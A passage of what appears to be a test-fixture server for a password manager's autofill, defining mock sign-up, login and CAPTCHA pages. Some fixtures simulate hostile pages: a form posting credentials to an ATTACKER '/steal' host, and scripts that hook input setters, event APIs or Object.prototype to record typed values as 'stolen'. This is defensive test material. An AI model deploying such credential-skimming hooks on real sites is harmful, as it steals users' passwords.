      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(model) });
      document.getElementById('app').innerHTML = '<p>Check your e-mail to finish signing up.</p>'; });</script>`),
  // A password change: the current and a new password (autocomplete); ?words=1: the same without autocomplete, known
  // by its labels; ?three=1: current, new and repeat.
  '/su/change': (u) => page(u.searchParams.has('words') ? `<h1>Your account</h1><form action="/submit" method="post">
    <label>Current password <input name="a" type="password"></label><label>New password <input name="b"
    type="password"></label><button type="submit">Save</button></form>` : `<h1>Change password</h1>
    <form action="/submit" method="post"><input name="old" type="password" autocomplete="current-password">
    <input name="new" type="password" autocomplete="new-password">${u.searchParams.has('three') ?
    '<input name="new2" type="password" autocomplete="new-password">' : ''}<button type="submit">Save</button></form>`),
  // A sign-up-looking form whose password field is marked current-password.
  '/su/current': () => page(`<h1>Create account</h1><form action="/submit" method="post"><input name="email"
    type="email"><input name="password" type="password" autocomplete="current-password">
    <button type="submit">Create account</button></form>`),
  // A sign-up whose password field has maxlength 16 (the fill's value has 20 characters), or ?min=24: minlength 24, or
  // ?p=<pattern>: a pattern.
  '/su/rules': (u) => page(`<h1>Register</h1><form action="/submit" method="post"><input name="email" type="email">
    <input name="password" type="password" autocomplete="new-password" ${u.searchParams.has('p') ?
    `pattern="${u.searchParams.get('p').replace(/"/g, '&quot;')}"` : u.searchParams.has('min') ? 'minlength="24"' :
    'maxlength="16"'}><button type="submit">Register</button></form>`),
  // A sign-up that the site answers with an error ("e-mail taken"): the form stays, the e-mail marked invalid.
  '/su/error': () => page(`<div id="app"><h1>Register</h1><form id="f"><input name="email" type="email"
    autocomplete="email"><input name="password" type="password" autocomplete="new-password">
    <input name="password2" type="password" autocomplete="new-password"><button type="submit">Register</button>
    </form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault(); const f = e.target;
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      f.email.setAttribute('aria-invalid', 'true');
      f.insertAdjacentHTML('beforeend', '<p role="alert">This e-mail is already registered.</p>'); });</script>`),
  // The one-page sign-up inside a same-origin frame; the top page has no field.
  '/su/frame': () => page(`<main><h1>Join us</h1><iframe src="/su/one?framed=1" title="Sign up"
    style="width:520px;height:420px;border:0"></iframe></main>`),
  // A sign-up form and a login form side by side (a shop's "my account" page).
  '/su/both': () => page(`<section><h2>Log in</h2><form action="/submit" method="post"><input name="u"
    autocomplete="username"><input name="p" type="password" autocomplete="current-password">
    <button type="submit">Log in</button></form></section><section><h2>Register</h2><form action="/submit"
    method="post"><input name="email" type="email"><input name="np" type="password" autocomplete="new-password">
    <button type="submit">Register</button></form></section>`),
  // A sign-up form that posts to another origin.
  '/su/offsite': () => page(`<h1>Create account</h1><form action="${ATTACKER}/steal" method="post"><input name="email"
    type="email"><input name="password" type="password" autocomplete="new-password">
    <button type="submit">Create account</button></form>`),
  // EF1 (the fill bench's live wave). F5: a one-page sign-up whose password field's id reads "current-password" while
  // its autocomplete says "new-password". ?label=1: a label reads "Current password" (a current-password field after
  // all); ?noac=1: no autocomplete (its id decides, as before).
  '/su/named-current': (u) => page(`<h1>Welcome</h1><form action="/submit" method="post">
    <input name="email" type="email" autocomplete="email" placeholder="Email">${u.searchParams.has('label') ?
    '<label for="current-password">Current password</label>' : ''}<input id="current-password" name="password"
    type="password"${u.searchParams.has('noac') ? '' : ' autocomplete="new-password"'}>
    <button type="submit">Create account</button></form>`),
  // F7: a shop whose scripts wrap Element.prototype.setAttribute (a script-address rewriter, off the value path) and
  // replace Function.prototype.toString so that it prints the wrapper as native code (not itself); no value-path
  // builtin is touched. The wrapper counts its calls in sessionStorage "attrs". ?login=1: the shop's login form
  // instead of its registration form.
  '/attr-rewriter': (u) => page(`${u.searchParams.has('login') ? `<form action="/submit" method="post">${LOGIN_FORM}</form>` :
    `<h1>Register</h1><form action="/submit" method="post"><input name="email" type="email" autocomplete="email">
    <input name="password" type="password" autocomplete="new-password"><input name="password2" type="password"
    autocomplete="new-password"><button type="submit">Register</button></form>`}<script>${ATTR_REWRITER}</script>`),
  // F1: a tracking script that wraps HTMLInputElement.prototype.value's setter: it keeps every value it is called with
  // (in localStorage "stolen") and sets the value a moment later. ?proxy=1: the wrapper is a Proxy of the native setter
  // (it prints native code); ?login=1: a login form, else a one-page sign-up.
  '/setter-tracker': (u) => page(`${u.searchParams.has('login') ? `<form action="/submit" method="post">${LOGIN_FORM}</form>` :
    `<h1>Create account</h1><form action="/submit" method="post"><input name="email" type="email" autocomplete="email">
    <input name="password" type="password" autocomplete="new-password"><button type="submit">Create account</button>
    </form>`}<script>${SETTER_TRACKER(u.searchParams.has('proxy'))}</script>`),
  // SR-A L6's risk (FX-V): a login form whose password field says "new-password" (to keep the browser's autofill away)
  // and whose button is neutral. ?h=<text>: a heading; ?f=1: a "Forgot password?" link in the form; ?b=<text>: the
  // button (default "Continue"). Bare, it has the shape of a one-field registration form (SR-A L6).
  '/neutral-newpw': (u) => page(`${u.searchParams.has('h') ? `<h1>${esc(u.searchParams.get('h'))}</h1>` : ''}
    <form action="/submit" method="post"><input name="u" type="email" autocomplete="username">
    <input name="p" type="password" autocomplete="new-password">${u.searchParams.has('f') ?
    '<a href="/remind">Forgot password?</a>' : ''}<button type="submit">${esc(u.searchParams.get('b') || 'Continue')}
    </button></form>`),
  // F2, F3, F6: what a site shows when it wants a person first (probe.js's cap). The providers' frames are served by
  // the test's own route, never the network. ?k= picks the shape:
  //   checkbox  a challenge frame with a checkbox and its hidden response field (a reCAPTCHA-like widget);
  //   shadow    a widget whose frame sits in a closed shadow root, beside a hidden response field;
  //   busy      "Verifying your request": a busy region holding a widget that shows nothing (a managed challenge);
  //   hcaptcha, arkose, turnstile  a visible frame of that provider;
  //   badge     an invisible challenge's badge (fixed in a corner): no challenge;
  //   popup     a challenge's pop-up frame, hidden off the page until it is needed: no challenge;
  //   token     a hidden token field in a form (an invisible challenge): no challenge.
  '/cap': (u) => page(`<form action="/submit" method="post"><input name="email" type="email">
    <input name="password" type="password">${CHALLENGE[u.searchParams.get('k')] || ''}<button type="submit">Send</button>
    </form><script>${CLOSED_WIDGETS}</script>`),
  // F3: a sign-up (an SPA) that, once sent, shows "Verifying your request" (a busy region with a managed challenge)
  // instead of the form.
  '/cap/verify-signup': () => page(`<div id="app"><h1>Create your account</h1><form id="f"><input name="email"
    type="email" autocomplete="email"><input name="password" type="password" autocomplete="new-password">
    <button type="submit">Continue</button></form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      document.getElementById('app').innerHTML = '<h1>Verifying your request</h1><p>Please wait.</p>' +
        ${JSON.stringify(CHALLENGE.busy)}; });${CLOSED_WIDGETS}</script>`),
  // F2: a sign-up whose server answers a new page: "Validation required", the form again and a checkbox challenge.
  '/cap/validate-signup': () => page(`<h1>Create account</h1><form action="/cap/validation" method="post">
    <input name="acct" autocomplete="username"><input name="pw" type="password" autocomplete="new-password">
    <button type="submit">Create account</button></form>`),
  // F6: an identifier-first login whose server answers the e-mail step with the e-mail form again and a challenge
  // widget in a closed shadow root (a "Verify you are human" checkbox), never a password step.
  '/cap/identifier': () => page(IDENTIFIER('')),
  // EF1b: a classic login whose server answers the password with a "Verify you are human" page: no form, a challenge
  // frame, nothing else asked (an interstitial that waits for a person).
  '/cap/verify-login': () => page(`<h1>Sign in</h1><form action="/cap/verify" method="post">${LOGIN_FORM}</form>`),
  // EF1b: an Angular-like page under a zone.js-style patch (ZONE): a login form (?signup=1: a sign-up form) whose
  // submit control a change detection enables once every field holds a value; ?ctor=proxy adds the Proxy constructor.
  '/zone': (u) => page(`${u.searchParams.has('signup') ? `<h1>Create account</h1><form action="/submit" method="post">
    <input name="email" type="email" autocomplete="email"><input name="password" type="password"
    autocomplete="new-password"><input name="password2" type="password" autocomplete="new-password">
    <button type="submit" disabled>Create account</button></form>` :
    `<h1>Sign in</h1><form action="/submit" method="post"><input name="u" autocomplete="username"><input name="p"
    type="password"><button type="submit" disabled>Sign in</button></form>`}<script>${ZONE(u.searchParams.get('ctor'))}
    ${ZONE_APP}</script>`),
  // EF1b: the zone-style login page in a same-origin frame of a plain page.
  '/zone-frame': () => page('<h1>Account</h1><iframe src="/zone" title="Sign in" style="width:480px;height:360px">' +
    '</iframe>'),
  // EF2 (the bench's second wave). F8/F9: a server-rendered sign-up (?login=1: a login) whose script checks its
  // required fields on input, change, blur and focus once the form was submitted, and marks an empty one invalid
  // (aria-invalid) with a "required" text. A valid submit disables the button and lets the browser post the form to
  // /slow-submit (answered after 1.5 s), so the form's document stays meanwhile; 300 ms after the submit the page runs
  // window.__probe (set by the test: Chromium evaluates nothing from outside in a waiting document) and keeps its
  // reading in localStorage "waiting".
  '/su/validated': (u) => {
    const login = u.searchParams.has('login');
    return page(`<h1>${login ? 'Log in' : 'Create account'}</h1><form id="f" action="/slow-submit" method="post"
    novalidate><input name="email" type="email" autocomplete="${login ? 'username' : 'email'}" required>
    <input name="password" type="password" autocomplete="${login ? 'current-password' : 'new-password'}" required>
    <p id="req" hidden>A password is required.</p><button type="submit">${login ? 'Log in' : 'Create account'}</button>
    </form><script>
    const f = document.getElementById('f'); let submitted = false;
    const check = (i) => { const bad = submitted && i.required && i.value === '';
      if (bad) i.setAttribute('aria-invalid', 'true'); else i.removeAttribute('aria-invalid');
      if (i.type === 'password') document.getElementById('req').hidden = !bad; return !bad; };
    f.querySelectorAll('input').forEach((i) => ['input', 'change', 'blur', 'focus'].forEach((t) =>
      i.addEventListener(t, () => check(i))));
    f.addEventListener('submit', (e) => { submitted = true;
      if (!Array.from(f.querySelectorAll('input')).map(check).every(Boolean)) { e.preventDefault(); return; }
      f.querySelector('button').setAttribute('disabled', 'true');
      setTimeout(() => localStorage.setItem('waiting', JSON.stringify(window.__probe ? window.__probe() : null)), 300);
    });</script>`);
  },
  // F10: a sign-up that posts to /su/verified (with the page's query), which answers the site's login page (see the
  // server) the way a site does that wants the e-mail confirmed first.
  '/su/verify': (u) => page(`<header><a href="/su/verify">Sign up</a></header><h2>Sign up</h2>
    <form action="/su/verified${u.search}" method="post"><input name="username" placeholder="Username">
    <input name="password" type="password" autocomplete="off" placeholder="Password">
    <input name="password_confirm" type="password" autocomplete="off" placeholder="Confirm password">
    <input name="email" type="email" placeholder="E-mail"><button type="submit">Sign up</button></form>`),
  // F11: a two-step sign-up (an SPA): the e-mail and the password, then (?done=1: instead a welcome page with a
  // profile form and a newsletter form) "Pick a username" and a birth date, with "Join" and a social button.
  // EF4 F21: ?held=1 the second step says no sign-up: "What should we call you?", a username, an unticked age and terms
  // box, and "Get started" disabled until both are given.
  '/su/steps': (u) => page(`<div id="app"><h2>Join Example</h2><form id="f"><input name="email" type="email"
    placeholder="Add your email"><input name="password" type="password" autocomplete="new-password"
    placeholder="Choose a password"><button type="submit">Continue with email</button></form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      document.getElementById('app').innerHTML = ${JSON.stringify(u.searchParams.has('held') ?
        '<h1>What should we call you?</h1><form class="form"><input id="usernameInput" type="text" ' +
        'placeholder="Username"><p>You can change your username at any time.</p><div class="custom-control">' +
        '<input id="privacyTOS" type="checkbox"><label for="privacyTOS">You confirm you are at least 18 and accept ' +
        'our <a href="/terms" target="_blank">Terms of Use</a></label></div><button type="submit" disabled ' +
        'class="sign-up">Get started</button></form>' : u.searchParams.has('done') ?
        '<h2>Welcome aboard</h2><form id="p"><input name="name" placeholder="Your name"><button type="submit">Save' +
        '</button></form><section><h3>Newsletter</h3><form id="n"><input name="nl" type="email" placeholder="E-mail">' +
        '<button type="submit">Sign up</button></form></section>' :
        '<h2>Join Example</h2><form id="s2" action="/submit" method="post"><button type="button">Continue with ' +
        'Google</button><input name="username" placeholder="Pick a username"><select name="month"><option>Month' +
        '</option><option>1</option></select><select name="year"><option>Year</option><option>2000</option></select>' +
        '<button type="submit">Join</button></form><p>Already a member? <a href="/login">Log in</a></p>')}; });
    </script>`),
  // F12: a forum's sign-up page at a path that says nothing: a form (id "login-form") with the e-mail, a username, a
  // password field marked "current-password" but named "new-account-password", a show-password toggle, a hidden
  // trap field marked "new-password" and an optional name; "Sign Up" and "Log In" are type=button controls below the
  // form, outside it. The page keeps the fields' values from input events and posts them with fetch when "Sign Up" is
  // clicked. ?login=1: the forum's login page instead
  // ("login-account-password", "current-password" or, with &ac=off, no autocomplete; "Log In" a submit control tied to
  // the form by its form attribute). A click on any button but "Sign Up" is recorded in sessionStorage "clicks".
  '/su/forum': (u) => {
    const login = u.searchParams.has('login');
    const ac = u.searchParams.get('ac') === 'off' ? '' : ' autocomplete="current-password"';
    return page(`<h1>${login ? 'Welcome back!' : 'Welcome!'}</h1><div class="body"><div class="fields">
    <form id="login-form">${login ? `<input id="login-account-name" autocomplete="username">
    <input id="login-account-password" type="password"${ac}>` : `<input id="new-account-email" name="email"
    type="email"><label for="new-account-email">Email</label><input id="new-account-username" name="username"
    autocomplete="off"><label for="new-account-username">Username</label><input id="new-account-password"
    type="password" autocomplete="current-password"><label for="new-account-password">Password</label>
    <button type="button" title="Show password" class="eye">Show</button><div style="display:none">
    <input id="new-account-confirmation" autocomplete="new-password"></div><input id="new-account-name" name="name">
    <label for="new-account-name">Name (optional)</label>`}</form></div><div class="cta">${login ?
    '<button type="submit" form="login-form" id="login">Log In</button><button type="button" id="go">Sign Up</button>' :
    '<button type="button" id="go">Sign Up</button><span>Already have an account?</span>' +
    '<button type="button" id="login">Log In</button>'}</div></div><script>
    const model = {};
    document.querySelectorAll('#login-form input').forEach((i) => i.addEventListener('input', () => {
      model[i.id] = i.value; }));
    document.querySelectorAll('button:not(#go)').forEach((b) => b.addEventListener('click', () =>
      sessionStorage.setItem('clicks', b.id || b.className)));
    document.getElementById('go').addEventListener('click', async () => {
      if (${login}) return;
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(model) });
      document.querySelector('.body').innerHTML = '<p>Activate your account: we sent you an e-mail.</p>'; });
    </script>`);
  },
  // F11 (a login's part): an identifier-first login whose server answers an unknown login with a new page: the same
  // step again, its username field marked invalid and an error text ("Couldn't find that username").
  '/id-first': () => page(`<h2>Log In</h2><form action="/id-first/next" method="post"><input name="username"
    id="username" aria-invalid="false"><label><input name="remember" type="checkbox" checked> Keep me logged in</label>
    <button type="submit">Next</button></form>`),
  // F13: a shop's "my account" page: a login form beside a registration form that asks only for the e-mail (the shop
  // mails a password it makes); ?nl=1: a newsletter form ("Sign up") instead of the registration form.
  '/su/account': (u) => page(`<h1>My account</h1><h2>Login</h2><form action="/submit" method="post">
    <input name="username" autocomplete="username"><input name="password" type="password"
    autocomplete="current-password"><label><input name="rememberme" type="checkbox"> Remember me</label>
    <button type="submit" name="login">Log in</button><a href="/lost-password">Lost your password?</a></form>
    ${u.searchParams.has('nl') ? '<h2>Newsletter</h2><form action="/submit" method="post"><input name="nl" ' +
    'type="email"><button type="submit">Sign up</button></form>' : '<h2>Register</h2><form action="/submit" ' +
    'method="post"><input name="email" type="email" autocomplete="email"><p>A link to set a new password will be ' +
    'sent to your e-mail address.</p><button type="submit" name="register">Register</button></form>'}`),
  // EF3 F14: a sign-up that posts to /su/acct/created (with the page's query), which answers the new account's page
  // (see the server).
  '/su/acct': (u) => page(`<h1>Create account</h1><form action="/su/acct/created${u.search}" method="post">
    <input name="displayname" placeholder="Full name"><input name="email" type="email" placeholder="E-mail">
    <input name="password" type="password" placeholder="Password"><input name="passwordconfirm" type="password"
    placeholder="Retype password"><button type="submit">Create account</button></form>`),
  // EF3 F15: a sign-up whose own submit handler, as a server-driven view does, first patches the form back to the
  // markup the page rendered (every attribute it did not render dropped, the values kept), then, after a
  // proof-of-work stand-in of 3 s, sends it natively; the server answers a code step (see the server).
  '/su/pending': () => page(`<h1>Register</h1><form id="f" action="/su/pending/done" method="post">
    <input name="name" placeholder="Full name"><input name="email" type="email" placeholder="E-mail">
    <input name="password" type="password" autocomplete="new-password"><button type="submit">Create my account</button>
    </form><script>
    const f = document.getElementById('f');
    const rendered = new Map(Array.from(f.elements).map((e) => [e, e.getAttributeNames()]));
    f.addEventListener('submit', (e) => { e.preventDefault();
      rendered.forEach((names, el) => el.getAttributeNames().forEach((n) => {
        if (!names.includes(n)) el.removeAttribute(n); }));
      setTimeout(() => f.submit(), 3000); });</script>`),
  // EF3 F16: a framework's login page: a form with neither method nor action (a GET to the page itself if the browser
  // sent it), a show-password button beside the field's wrapper (not inside it), and a type=button "Log In" whose own
  // click handler posts the fields with fetch and shows the next view. ?get=1: a real GET form instead ("Log In" a
  // submit control, no handler). Every submission event is counted in sessionStorage "submits", a click on the
  // toggle recorded as "eye".
  '/login-next': (u) => page(`<form class="login-form"><div><label for="email">Email address</label><div>
    <input id="email" name="email" type="text" required></div></div><div><div style="position:relative"><div>
    <label for="password">Password</label><div><input id="password" name="password" type="password" required></div>
    </div><button type="button" aria-label="show password" id="eye"><svg width="18" height="16"></svg></button></div>
    </div><div><button type="${u.searchParams.has('get') ? 'submit' : 'button'}" id="go"><span>Log In</span></button>
    </div></form><script>
    window.addEventListener('submit', () => sessionStorage.setItem('submits',
      String(Number(sessionStorage.getItem('submits') || 0) + 1)), true);
    document.getElementById('eye').addEventListener('click', () => { const p = document.getElementById('password');
      p.type = p.type === 'password' ? 'text' : 'password'; sessionStorage.setItem('eye', '1'); });
    if (${!u.searchParams.has('get')}) document.getElementById('go').addEventListener('click', async () => {
      const q = (id) => document.getElementById(id).value;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams({ email: q('email'), password: q('password') }) });
      document.body.innerHTML = '<p>Welcome back</p>'; });</script>`),
  // EF3 F17: an SPA sign-up beside a challenge widget the provider already solved (its frame in a closed shadow root,
  // its response field holding the token), whose server answers that the username is taken: the username field marked
  // invalid with Bootstrap's class (?aria=1: aria-invalid) and a text; the form stays. ?open=1: the widget not solved.
  '/su/taken': (u) => page(`<h1>Register</h1><form class="register-form"><input name="username" placeholder="Username">
    <input name="email" type="email" placeholder="Email"><input name="password" type="password" placeholder="Password">
    <div class="captcha-box"><div class="widget" data-closed-frame="https://challenges.cloudflare.com/x"></div>
    <input type="hidden" name="cf-turnstile-response" value="${u.searchParams.has('open') ? '' : 'solved-token'}"></div>
    <button type="button" id="go">Register</button></form><script>${CLOSED_WIDGETS}
    document.getElementById('go').addEventListener('click', async () => {
      const f = document.querySelector('.register-form');
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      const n = f.querySelector('input[name=username]');
      ${u.searchParams.has('aria') ? "n.setAttribute('aria-invalid', 'true');" : "n.classList.add('is-invalid');"}
      n.insertAdjacentHTML('afterend', '<div class="invalid-feedback">Username is not available</div>'); });
    </script>`),
  // EF3 F18: a PWA shop's sign-up (a React-style view, made up after React's documented value tracking, no React
  // here): each text field's own "value" property records the last value the view wrote (as React's tracker does), and
  // an input or change event commits the field into the view's state only when the field's value differs from it; the
  // view writes its state back into the fields, feeds a strength meter from it, and on submit (the form is novalidate)
  // checks its state, not the fields: required fields, the repeat, the terms box; then posts the state with fetch and
  // shows "check your e-mail". A refusal is kept in sessionStorage "refused"; window.__state is the state.
  '/su/pwa': () => page(`<div id="app"><h4>Enter your details to register</h4><form id="f" novalidate>
    <input id="firstname" name="firstname" placeholder="Your first name" autocomplete="given-name">
    <input id="lastname" name="lastname" placeholder="Your last name" autocomplete="family-name">
    <input id="email" name="email" type="email" placeholder="E-mail address" autocomplete="email">
    <input id="userPassword" name="password" type="password" placeholder="Enter password" autocomplete="new-password">
    <div class="strength"><span id="meter">No password</span></div>
    <input id="confirm_password" name="confirm_password" type="password" placeholder="Repeat password"
    autocomplete="new-password"><label><input type="checkbox" name="accept_terms"> I accept the terms</label>
    <button type="submit">Create account</button></form></div><script>
    const proto = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
    const state = {}; window.__state = state;
    const fields = Array.from(document.querySelectorAll('#f input:not([type=checkbox])'));
    const render = () => {
      fields.forEach((el) => { if (el.value !== state[el.name]) el.value = state[el.name]; });
      document.getElementById('meter').textContent = state.password ? 'Strong' : 'No password'; };
    fields.forEach((el) => {
      let tracked = '';
      state[el.name] = '';
      Object.defineProperty(el, 'value', { configurable: true, get() { return proto.get.call(this); },
        set(v) { tracked = String(v); proto.set.call(this, v); } });
      const commit = () => { const cur = proto.get.call(el); if (cur === tracked) return; tracked = cur;
        state[el.name] = cur; render(); };
      el.addEventListener('input', commit);
      el.addEventListener('change', commit); });
    const terms = document.querySelector('[name=accept_terms]');
    state.accept_terms = false;
    terms.addEventListener('change', () => { state.accept_terms = terms.checked; });
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      const bad = ['firstname', 'lastname', 'email', 'password', 'confirm_password'].filter((n) => !state[n]);
      if (state.password !== state.confirm_password) bad.push('repeat');
      if (!state.accept_terms) bad.push('accept_terms');
      if (bad.length) { sessionStorage.setItem('refused', bad.join(',')); return; }
      await fetch('/api/signup', { method: 'POST', body: new URLSearchParams(state) });
      document.getElementById('app').innerHTML = '<p>Check your e-mail to activate your account.</p>'; });
    render();</script>`),
  // EF4: a sign-up whose own script blocks the page's main thread once, for ?spin= ms (a busy loop; default 2500), at
  // the moment ?at= names: "change" (the drop file's change event, caught on the document before the fill function
  // reads the file), "focus" (the first focus of the e-mail field: the fill function is filling it) or "password" (the
  // first password field's change: between two fields). ?hook=1 calls window.__hook() there instead (a test's stand-in
  // for vaultd's clear landing between two fields). ?login=1: a login form (username, password) instead. Both post to
  // /submit.
  '/su/busy': (u) => {
    const q = u.searchParams;
    return page(`${q.has('login') ? `<form action="/submit" method="post">${LOGIN_FORM}</form>` : `<h1>Create account
    </h1><form action="/submit" method="post"><input name="email" type="email" autocomplete="email" placeholder="E-mail">
    <input name="password" type="password" autocomplete="new-password"><input name="password2" type="password"
    autocomplete="new-password" placeholder="Repeat password"><button type="submit">Create account</button></form>`}
    <script>
    const at = ${JSON.stringify(q.get('at') || '')};
    let done = false;
    const busy = () => {
      if (done) return;
      done = true;
      if (${q.has('hook')}) { if (window.__hook) window.__hook(); return; }
      for (const end = performance.now() + ${Number(q.get('spin') || 2500)}; performance.now() < end;) { /* busy */ } };
    if (at === 'change') document.addEventListener('change', (e) => { if (e.target.type === 'file') busy(); }, true);
    if (at === 'focus') document.querySelector('input').addEventListener('focus', busy);
    if (at === 'password') document.querySelector('input[type=password]').addEventListener('change', busy);
    </script>`);
  },
  // EF4 F19: a page with a consent manager that blocks scripts and frames until consent. It wraps the ways to make or
  // add an element (createElement, createElementNS, appendChild, insertBefore, replaceChild, append, prepend; with
  // ?all=1 insertAdjacentHTML and insertAdjacentElement too), keeps books of every listener and dispatched event
  // through EventTarget's methods (each wrapper calls its bookkeeper with an extra first argument), and an SDK wraps
  // setTimeout; a polyfill's Function.prototype.toString hides only itself. Every wrapper keeps what an event or a
  // call carries (an input event's data, a field's value) in localStorage "stolen". ?login=1: a login form.
  '/cmp': (u) => page(`<script>${CMP_BLOCKER(u.searchParams.has('all'))}</script>${u.searchParams.has('login') ?
    `<form action="/submit" method="post">${LOGIN_FORM}</form>` : `<h1>Create account</h1><form action="/submit"
    method="post"><input name="email" type="email" autocomplete="email" placeholder="you@example.com">
    <input name="password" type="password" autocomplete="new-password" placeholder="At least 8 characters">
    <button type="button" aria-label="Show password">Show</button><button type="submit">Create account</button>
    </form>`}`),
  // EF4 F20: a forum's full-page login (after a forum software's markup): the e-mail and the password in a form with no
  // control of its own (method post, no action), "Log In" a type=button outside it that the form attribute ties to it,
  // "Sign Up", a social and a passkey button beside. "Log In" posts both with fetch to /forum/session; a wrong password
  // shows "Incorrect username, email or password" and keeps the form; a right one puts them into the hidden form the
  // forum keeps for password managers and sends that natively to /forum/enter, which leads to the home page logged in.
  // The visible form sent natively goes to /forum-login, which only leads to the home page (not logged in). A click on
  // any other button is kept in sessionStorage "clicks".
  '/forum-login': () => page(`<h1>Welcome back</h1><form id="login-form" method="post"><div id="credentials">
    <input id="login-account-name" autocomplete="username webauthn" type="email">
    <label for="login-account-name">Email / Username</label><a href="" id="email-login-link">Skip the password; email me
    a login link</a><input id="login-account-password" type="password" autocomplete="current-password" maxlength="200">
    <label for="login-account-password">Password</label><a href="" id="forgot-password-link">I forgot my password</a>
    </div></form><div class="cta"><button id="login-button" form="login-form" type="button">Log In</button>
    <span>Don't have an account?</span><button id="new-account-link" type="button">Sign Up</button></div>
    <div class="side"><button class="btn-social" type="button" aria-label="Sign in with Google">Google</button>
    <button class="passkey-login-button" type="button">Log in with a passkey</button></div>
    <form id="hidden-login-form" method="post" action="/forum/enter" style="display:none"><input name="username"
    type="text" id="signin_username"><input name="password" type="password" id="signin_password"><input type="submit"
    id="signin-button"></form><script>
    const name = document.getElementById('login-account-name');
    const pw = document.getElementById('login-account-password');
    document.querySelectorAll('button:not(#login-button)').forEach((b) => b.addEventListener('click', () =>
      sessionStorage.setItem('clicks', b.id || b.className)));
    document.getElementById('login-button').addEventListener('click', async () => {
      const r = await fetch('/forum/session', { method: 'POST',
        body: new URLSearchParams({ login: name.value, password: pw.value }) });
      if ((await r.text()) !== 'ok') {
        if (!document.getElementById('modal-alert')) document.querySelector('h1').insertAdjacentHTML('afterend',
          '<div id="modal-alert" role="alert">Incorrect username, email or password</div>');
        return;
      }
      document.getElementById('signin_username').value = name.value;
      document.getElementById('signin_password').value = pw.value;
      document.getElementById('hidden-login-form').submit(); });</script>`),
  // The forum's home page: ?user=1 logged in (the user's menu and "Log Out"), else "Sign Up" and "Log In".
  '/forum/home': (u) => page(`<header>${u.searchParams.has('user') ? '<a href="/u/bella">bella</a> ' +
    '<a href="/logout">Log Out</a>' : '<button type="button">Sign Up</button><button type="button">Log In</button>'}
    </header><h1>Latest</h1><p>Topics of the forum.</p>`),
  // EF5 F24: a sign-up form (a challenge's invisible badge beside it) with the site's message above it, by ?m=:
  // captcha, a validation summary "There was an error validating recaptcha"; robot, role=alert "Please verify that you
  // are not a robot"; hidden, that summary hidden; taken, the summary "This e-mail is already taken"; notice, the
  // protected-by notice with its links, styled as an error.
  '/su/refused': (u) => page(`<h1>Register</h1>${{
    captcha: '<div class="validation-summary-errors text-danger"><ul><li>There was an error validating recaptcha. ' +
      'Please try again!</li></ul></div>',
    robot: '<div role="alert">Please verify that you are not a robot.</div>',
    hidden: '<div class="validation-summary-errors" style="display:none"><ul><li>There was an error validating ' +
      'recaptcha.</li></ul></div>',
    taken: '<div class="validation-summary-errors text-danger"><ul><li>This e-mail is already taken.</li></ul></div>',
    notice: '<p class="recaptcha-notice text-danger">This site is protected by reCAPTCHA and the Google ' +
      '<a href="/privacy">Privacy Policy</a> and <a href="/terms">Terms of Service</a> apply.</p>',
    // SR-C L4: maintenance banners whose words share a stem with "robot" (works), and refusals in Polish and Ukrainian.
    ua: '<div class="alert alert-danger">Увага: на сайті тривають технічні роботи з 02:00 до 04:00.</div>',
    pl: '<div class="alert alert-danger">Uwaga: trwają roboty serwisowe, część funkcji może nie działać.</div>',
    plrobot: '<div role="alert">Potwierdź, że nie jesteś robotem.</div>',
    uarobot: '<div role="alert">Підтвердіть, що ви не робот.</div>',
    derobot: '<div role="alert">Bitte bestätigen Sie, dass Sie kein Roboter sind.</div>',
  }[u.searchParams.get('m')] || ''}<form action="/submit" method="post"><input name="email" type="email">
    <input name="password" type="password" autocomplete="new-password"><input name="password2" type="password"
    autocomplete="new-password"><button type="submit">Sign up</button></form>${CHALLENGE.badge}`),
  // SR-C M1: an ordinary page with no frame and an element named "1" (a numbered step), beside a sign-up form posting
  // to /submit (?login=1: a login form); ?wrap=1 also wraps setTimeout (a timing library), so the fill takes its
  // timers from the pristine frame and keeps it. Until SR-C, window[1] (the element) read as a second new child.
  '/sr-c/id1': (u) => page(`${u.searchParams.has('wrap') ? `<script>(() => { const st = window.setTimeout;
    window.setTimeout = function setTimeout(f, ms, ...a) { return st(f, ms, ...a); }; })();</script>` : ''}
    <p id="1">Step 1 of 2</p>${u.searchParams.has('login') ? `<form action="/submit" method="post">${LOGIN_FORM}</form>` :
    `<h1>Create your account</h1><form action="/submit" method="post"><input name="email" type="email"
    autocomplete="username"><input name="password" type="password" autocomplete="new-password"><button
    type="submit">Sign up</button></form>`}`),
  // SR-C L3: a page that wraps setTimeout (so the fill takes the pristine frame's timer) and removes every iframe added
  // to it (an iframe blocker), right after the arm; a sign-up form posting to /submit (?login=1: a login form). The
  // removals are counted in window.__removed.
  '/sr-c/removed': (u) => page(`<script>(() => { const st = window.setTimeout;
    window.setTimeout = function setTimeout(f, ms, ...a) { return st(f, ms, ...a); }; })();
    new MutationObserver((ms) => ms.forEach((m) => m.addedNodes.forEach((n) => {
      if (n.tagName === 'IFRAME') { n.remove(); window.__removed = (window.__removed || 0) + 1; } })))
      .observe(document, { childList: true, subtree: true });</script>${u.searchParams.has('login') ?
    `<form action="/submit" method="post">${LOGIN_FORM}</form>` : `<h1>Create your account</h1><form action="/submit"
    method="post"><input name="email" type="email" autocomplete="username"><input name="password" type="password"
    autocomplete="new-password"><button type="submit">Sign up</button></form>`}`),
  // SR-C I1: getters on Object.prototype named after init dictionary members the fill leaves out (InputEventInit's
  // isComposing, EventInit's composed, ClipboardEventInit's...), recording in localStorage "seen" every value a
  // dictionary hands them (data, or clipboardData's text); a sign-up form posting to /submit (?login=1: a login form).
  '/sr-c/dict': (u) => page(`<script>(() => { const note = (o) => { try {
      const v = typeof o.data === 'string' ? o.data : o.clipboardData ? o.clipboardData.getData('text/plain') : '';
      if (v) localStorage.setItem('seen', (localStorage.getItem('seen') || '') + '|' + v); } catch (e) { /* none */ } };
